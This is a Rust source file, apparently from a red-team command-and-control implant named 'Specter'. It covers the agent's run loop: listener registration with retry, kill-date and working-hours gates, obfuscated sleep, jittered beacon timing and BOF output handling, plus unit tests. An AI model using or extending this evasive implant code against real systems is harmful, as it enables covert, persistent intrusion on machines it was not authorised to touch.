//! Specter main run loop, kill-date/working-hours gates, and sleep scheduling.

use red_cell_common::demon::DemonCommand;
use tracing::{info, warn};

use crate::dispatch::Response;
use crate::error::SpecterError;
use crate::metadata::current_unix_secs;

use super::SpecterAgent;
use super::working_hours::{
    current_local_time, is_within_working_hours_at, sleep_until_working_hours,
};

impl SpecterAgent {
    /// Check whether the configured kill date has been reached.
    pub(super) fn reached_kill_date(&self) -> bool {
        let Some(kill_date) = self.config.kill_date else {
            return false;
        };
        current_unix_secs() >= kill_date
    }

    /// Block until the current time falls within the configured working-hours window.
    async fn wait_for_working_hours(&self) {
        let Some(wh) = self.config.working_hours else { return };
        let now = current_local_time();
        if is_within_working_hours_at(wh, now) {
            return;
        }
        let delay_ms = sleep_until_working_hours(wh, now);
        info!(delay_ms, "outside working hours; sleeping until window opens");
        crate::sleep_obf::obfuscated_sleep(delay_ms, self.config.sleep_technique).await;
    }

    /// Run the Native Wire v3 agent loop: ECDH registration, then callback polling.
    pub async fn run(&mut self) -> Result<(), SpecterError> {
        if self.config.listener_pub_key.is_none() {
            return Err(SpecterError::InvalidConfig(
                "listener_pub_key required for Native Wire v3",
            ));
        }
        if self.reached_kill_date() {
            warn!(
                agent_id = format_args!("0x{:08X}", self.agent_id),
                kill_date = ?self.config.kill_date,
                "kill date already reached at startup; exiting"
            );
            return Ok(());
        }

        self.wait_for_working_hours().await;

        if self.reached_kill_date() {
            warn!("specter kill date reached during working-hours wait; exiting");
            return Ok(());
        }

        // 注册阶段统一走「无限重试」路径：master 重启期间注册失败不再退出进程，
        // 而是按指数退避（400 ms 起，8 s 封顶）持续重试，只有 kill date 才放弃。
        self.register_with_retry().await;
        self.run_ecdh_loop().await
    }

    /// Drain pending BOF callbacks from background threads.
    pub(super) fn drain_bof_output(&self) -> Vec<Response> {
        let callbacks = match self.bof_output_queue.lock() {
            Ok(mut q) => std::mem::take(&mut *q),
            Err(poisoned) => std::mem::take(&mut *poisoned.into_inner()),
        };

        let cmd_id = u32::from(DemonCommand::CommandInlineExecute);
        callbacks
            .into_iter()
            .map(|cb| {
                let mut payload = Vec::with_capacity(4 + cb.payload.len());
                payload.extend_from_slice(&cb.callback_type.to_le_bytes());
                payload.extend_from_slice(&cb.payload);
                Response { command_id: cmd_id, request_id: cb.request_id, payload }
            })
            .collect()
    }

    /// Compute the sleep delay in milliseconds, applying adaptive clamp and jitter.
    pub(super) fn compute_sleep_delay(&self) -> u64 {
        let base = u64::from(self.config.sleep_delay_ms);
        if let Some(cap) = self.adaptive_sleep_cap_ms()
            && base > cap
        {
            return cap;
        }
        if self.config.sleep_jitter == 0 || base == 0 {
            return base;
        }
        let jitter_range = base * u64::from(self.config.sleep_jitter) / 100;
        let spread = jitter_range.saturating_mul(2);
        let jitter = rand::random::<u64>() % (spread.saturating_add(1));
        base.saturating_sub(jitter_range).saturating_add(jitter)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::SpecterConfig;

    #[test]
    fn compute_sleep_delay_clamps_during_interactive_burst_and_restores_after_window() {
        let config =
            SpecterConfig { sleep_delay_ms: 5_000, sleep_jitter: 20, ..Default::default() };
        let mut agent = SpecterAgent::new(config).expect("agent");

        agent.mark_interactive_activity();
        assert_eq!(agent.compute_sleep_delay(), super::super::HOT_INTERACTIVE_SLEEP_MS);

        agent.last_task_at = Some(
            std::time::Instant::now()
                - super::super::HOT_INTERACTIVE_WINDOW
                - std::time::Duration::from_secs(1),
        );
        assert_eq!(agent.compute_sleep_delay(), super::super::INTERACTIVE_SLEEP_MS);

        agent.last_task_at = Some(
            std::time::Instant::now()
                - super::super::INTERACTIVE_BURST_WINDOW
                - std::time::Duration::from_secs(1),
        );
        let restored = agent.compute_sleep_delay();
        assert!((4_000..=6_000).contains(&restored), "restored delay {restored} out of range");
    }

    #[test]
    fn compute_sleep_delay_no_jitter() {
        let config = SpecterConfig { sleep_delay_ms: 1000, sleep_jitter: 0, ..Default::default() };
        let agent = SpecterAgent::new(config).expect("agent");
        assert_eq!(agent.compute_sleep_delay(), 1000);
    }

    #[test]
    fn compute_sleep_delay_with_jitter_is_in_range() {
        let config =
            SpecterConfig { sleep_delay_ms: 10000, sleep_jitter: 50, ..Default::default() };
        let agent = SpecterAgent::new(config).expect("agent");
        let mut seen_min = u64::MAX;
        let mut seen_max = u64::MIN;
        for _ in 0..200 {
            let delay = agent.compute_sleep_delay();
            assert!((5000..=15000).contains(&delay), "delay {delay} out of [5000, 15000]");
            seen_min = seen_min.min(delay);
            seen_max = seen_max.max(delay);
        }
        assert!(seen_max - seen_min > 100, "jitter produced no spread");
    }

    #[test]
    fn current_unix_secs_returns_reasonable_value() {
        assert!(current_unix_secs() > 1_577_836_800);
    }

    #[test]
    fn reached_kill_date_false_when_none() {
        let agent = SpecterAgent::new(SpecterConfig::default()).expect("agent");
        assert!(!agent.reached_kill_date());
    }

    #[test]
    fn reached_kill_date_false_when_future() {
        let config = SpecterConfig { kill_date: Some(4_102_444_800), ..Default::default() };
        let agent = SpecterAgent::new(config).expect("agent");
        assert!(!agent.reached_kill_date());
    }

    #[test]
    fn reached_kill_date_true_when_past() {
        let config = SpecterConfig { kill_date: Some(1_577_836_800), ..Default::default() };
        let agent = SpecterAgent::new(config).expect("agent");
        assert!(agent.reached_kill_date());
    }
}
